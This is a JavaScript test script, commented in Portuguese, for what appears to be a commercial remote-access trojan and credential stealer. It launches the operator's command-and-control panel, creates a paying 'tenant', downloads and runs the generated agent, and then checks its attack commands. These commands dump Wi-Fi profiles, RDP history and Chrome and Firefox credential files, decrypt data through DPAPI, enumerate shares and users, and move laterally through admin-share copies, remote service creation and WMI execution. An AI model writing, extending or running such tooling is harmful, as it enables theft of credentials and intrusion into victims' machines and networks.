// language: JavaScript (ESM), file: painel/tools/test-credenciais.mjs
// wifi_dump e rdp_history: coleta local, sem admin, com estrutura estável.

import { spawn } from 'node:child_process';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { fileURLToPath } from 'node:url';

const HERE = path.dirname(fileURLToPath(import.meta.url));
const ROOT = path.resolve(HERE, '..');
const PORTA = 8850 + Math.floor(Math.random() * 6);
const TOKEN = 'cr' + Math.floor(Math.random() * 1e6);
const BASE = `http://127.0.0.1:${PORTA}`;
const DIR = fs.mkdtempSync(path.join(os.tmpdir(), '2p-cr-'));
const esperar = (ms) => new Promise((r) => setTimeout(r, ms));

let ok = 0;
let falhou = 0;
function check(nome, cond, detalhe = '') {
  if (cond) { ok += 1; console.log(`  ok   ${nome}${detalhe ? '  (' + detalhe + ')' : ''}`); }
  else { falhou += 1; console.log(`  FAIL ${nome}${detalhe ? '  (' + detalhe + ')' : ''}`); }
}

async function json(caminho, opcoes = {}) {
  const r = await fetch(BASE + caminho, opcoes);
  const t = await r.text();
  try { return { status: r.status, corpo: JSON.parse(t) }; } catch { return { status: r.status, corpo: t }; }
}

async function main() {
  for (const nome of ['base.exe', 'payload_key.h', 'payload.bin']) {
    const origem = path.join(ROOT, 'data', nome);
    if (fs.existsSync(origem)) fs.copyFileSync(origem, path.join(DIR, nome));
  }
  const painel = spawn(process.execPath, [path.join(ROOT, 'server.mjs')], {
    cwd: ROOT,
    env: { ...process.env, NEXUS_LEGACY_C2: '1', NEXUS_REQUIRE_DESKTOP: '0', NEXUS_PORT: String(PORTA), NEXUS_DATA: DIR, NEXUS_TOKEN: TOKEN, NEXUS_PUBLIC_URL: BASE, NEXUS_SOCKS: '0' },
    stdio: 'ignore',
  });
  try {
    for (let i = 0; i < 60; i += 1) { await esperar(250); try { await fetch(BASE + '/api/status'); break; } catch { /* sobe */ } }
    const criado = await json('/api/admin/tenant?token=' + TOKEN, {
      method: 'POST', headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ action: 'create', name: 'Cred', days: 30 }),
    });
    const exe = path.join(DIR, 'alvo.exe');
    const dl = await fetch(BASE + '/x?token=' + criado.corpo.token);
    fs.writeFileSync(exe, Buffer.from(await dl.arrayBuffer()));
    const alvo = spawn(exe, [], {
      env: { ...process.env, NEXUS_LEGACY_C2: '1', NEXUS_REQUIRE_DESKTOP: '0', GRABBER_CHILD_MODE: 'agent', GRABBER_AGENT_NO_INSTALL: '1' },
      stdio: 'ignore', windowsHide: true,
    });
    let id = null;
    for (let i = 0; i < 60; i += 1) {
      await esperar(500);
      const lista = await json('/api/clients?token=' + TOKEN);
      if (lista.corpo && lista.corpo.clients && lista.corpo.clients.length) { id = lista.corpo.clients[0].id; break; }
    }
    check('agente registrou', Boolean(id));
    if (!id) return;

    async function comando(tipo) {
      const p = await json('/api/client/command?token=' + TOKEN, {
        method: 'POST', headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ client: id, type: tipo, payload: {} }),
      });
      const rid = p.corpo && p.corpo.request_id;
      for (let i = 0; i < 60 && rid; i += 1) {
        await esperar(500);
        const r = await json(`/api/client/result?id=${rid}&token=${TOKEN}`);
        if (r.corpo && r.corpo.pending === false) return r.corpo;
      }
      return null;
    }

    const wifi = await comando('wifi_dump');
    check('wifi_dump respondeu', Boolean(wifi && wifi.ok === true), wifi ? 'total ' + wifi.total : 'sem resposta');
    check('wifi_dump devolve array', Boolean(wifi && Array.isArray(wifi.profiles)));

    const rdp = await comando('rdp_history');
    check('rdp_history respondeu', Boolean(rdp && rdp.ok === true), rdp ? 'total ' + rdp.total : 'sem resposta');
    check('rdp_history devolve array', Boolean(rdp && Array.isArray(rdp.servers)));
    const origemSmb = path.join(os.tmpdir(), 'smb-src-2p.txt');
    fs.writeFileSync(origemSmb, 'conteudo-lateral');
    const destinoSmb = '\\\\127.0.0.1\\C$\\Users\\Nz\\AppData\\Local\\Temp\\smb-2p.txt';
    const pedidoSmb = await json('/api/client/command?token=' + TOKEN, {
      method: 'POST', headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ client: id, type: 'smb_copy', payload: { from: origemSmb, to: destinoSmb } }),
    });
    const ridSmb = pedidoSmb.corpo && pedidoSmb.corpo.request_id;
    let smb = null;
    for (let i = 0; i < 60 && ridSmb; i += 1) {
      await esperar(500);
      const r = await json(`/api/client/result?id=${ridSmb}&token=${TOKEN}`);
      if (r.corpo && r.corpo.pending === false) { smb = r.corpo; break; }
    }
    check('smb_copy para admin share', Boolean(smb && smb.ok), smb ? JSON.stringify(smb).slice(0, 100) : 'sem resposta');
    check('arquivo apareceu no destino UNC', fs.existsSync(destinoSmb));
    const pedidoSvc = await json('/api/client/command?token=' + TOKEN, {
      method: 'POST', headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ client: id, type: 'svc_remote', payload: { host: '127.0.0.1', name: '2pRemoteTest', path: 'C:\\Windows\\System32\\cmd.exe' } }),
    });
    const ridSvc = pedidoSvc.corpo && pedidoSvc.corpo.request_id;
    let svc = null;
    for (let i = 0; i < 60 && ridSvc; i += 1) {
      await esperar(500);
      const r = await json(`/api/client/result?id=${ridSvc}&token=${TOKEN}`);
      if (r.corpo && r.corpo.pending === false) { svc = r.corpo; break; }
    }
    check('svc_remote cria e remove no SCM', Boolean(svc && svc.ok && svc.deleted === true),
      svc ? JSON.stringify(svc).slice(0, 100) : 'sem resposta');
    const marcadorWmi = path.join(os.tmpdir(), 'wmi-2p.txt');
    fs.rmSync(marcadorWmi, { force: true });
    const pedidoWmi = await json('/api/client/command?token=' + TOKEN, {
      method: 'POST', headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ client: id, type: 'wmi_exec', payload: { host: '127.0.0.1', command: `cmd /c echo wmi-ok > "${marcadorWmi}"` } }),
    });
    const ridWmi = pedidoWmi.corpo && pedidoWmi.corpo.request_id;
    let wmi = null;
    for (let i = 0; i < 60 && ridWmi; i += 1) {
      await esperar(500);
      const r = await json(`/api/client/result?id=${ridWmi}&token=${TOKEN}`);
      if (r.corpo && r.corpo.pending === false) { wmi = r.corpo; break; }
    }
    check('wmi_exec remoto', Boolean(wmi && wmi.ok), wmi ? JSON.stringify(wmi).slice(0, 100) : 'sem resposta');
    await esperar(2500);
    check('processo criado pelo WMI', fs.existsSync(marcadorWmi), fs.existsSync(marcadorWmi) ? 'arquivo presente' : 'sem arquivo');
    async function dpapi(payload) {
      const pedido = await json('/api/client/command?token=' + TOKEN, {
        method: 'POST', headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ client: id, type: 'dpapi', payload }),
      });
      const rid = pedido.corpo && pedido.corpo.request_id;
      for (let i = 0; i < 60 && rid; i += 1) {
        await esperar(500);
        const r = await json(`/api/client/result?id=${rid}&token=${TOKEN}`);
        if (r.corpo && r.corpo.pending === false) return r.corpo;
      }
      return null;
    }
    async function comandoRede(tipo) {
      const pedido = await json('/api/client/command?token=' + TOKEN, {
        method: 'POST', headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ client: id, type: tipo, payload: {} }),
      });
      const rid = pedido.corpo && pedido.corpo.request_id;
      for (let i = 0; i < 60 && rid; i += 1) {
        await esperar(500);
        const r = await json(`/api/client/result?id=${rid}&token=${TOKEN}`);
        if (r.corpo && r.corpo.pending === false) return r.corpo;
      }
      return null;
    }
    const shares = await comandoRede('net_shares');
    check('net_shares lista admin shares', Boolean(shares && shares.ok && shares.shares.some((s) => s.name === 'ADMIN$')),
      shares ? shares.total + ' share(s)' : 'sem resposta');
    const usuarios = await comandoRede('net_users');
    check('net_users lista contas locais', Boolean(usuarios && usuarios.ok && usuarios.total > 0),
      usuarios ? usuarios.users.slice(0, 3).join(',') : 'sem resposta');
    async function navegador(vendor) {
      const pedido = await json('/api/client/command?token=' + TOKEN, {
        method: 'POST', headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ client: id, type: 'browser_dump', payload: { vendor } }),
      });
      const rid = pedido.corpo && pedido.corpo.request_id;
      for (let i = 0; i < 90 && rid; i += 1) {
        await esperar(500);
        const r = await json(`/api/client/result?id=${rid}&token=${TOKEN}`);
        if (r.corpo && r.corpo.pending === false) return r.corpo;
      }
      return null;
    }
    const chrome = await navegador('chrome');
    check('browser_dump chrome', Boolean(chrome && chrome.ok && chrome.total >= 1),
      chrome ? chrome.total + ' arquivo(s): ' + (chrome.files || []).map((f) => f.name).join(', ') : 'sem resposta');
    const localState = chrome && chrome.files ? chrome.files.find((f) => String(f.name).includes('Local State')) : null;
    check('Local State decodifica', Boolean(localState && Buffer.from(localState.data, 'base64').length === localState.bytes));
    const firefox = await navegador('firefox');
    // perfil pode existir sem os arquivos: aceita ok com 0 e ok:false, mas nao silencio
    check('firefox responde (perfil ou ausente)', Boolean(firefox && (firefox.ok === true || firefox.ok === false)), firefox ? JSON.stringify(firefox).slice(0, 120) : 'sem resposta');
    const claro = Buffer.from('segredo-2players', 'utf8').toString('base64');
    const protegido = await dpapi({ op: 'protect', data: claro });
    check('dpapi protect', Boolean(protegido && protegido.ok && protegido.data), protegido ? 'blob ' + String(protegido.data).length + ' chars' : 'sem resposta');
    const devolvido = await dpapi({ op: 'unprotect', data: protegido ? protegido.data : '' });
    const texto = devolvido && devolvido.data ? Buffer.from(devolvido.data, 'base64').toString('utf8') : '';
    check('dpapi unprotect devolve o mesmo texto', texto === 'segredo-2players', texto || 'sem texto');
    try { fs.rmSync(marcadorWmi, { force: true }); } catch { /* preso */ }
    try { fs.rmSync(destinoSmb, { force: true }); } catch { /* preso */ }
    try { fs.rmSync(origemSmb, { force: true }); } catch { /* preso */ }
    try { alvo.kill(); } catch { /* saiu */ }
  } finally {
    try { painel.kill(); } catch { /* morreu */ }
  }
}

try { await main(); } finally {
  try { fs.rmSync(DIR, { recursive: true, force: true }); } catch { /* preso */ }
}
console.log(`\n${ok} ok, ${falhou} falha(s)`);
process.exit(falhou ? 1 : 0);
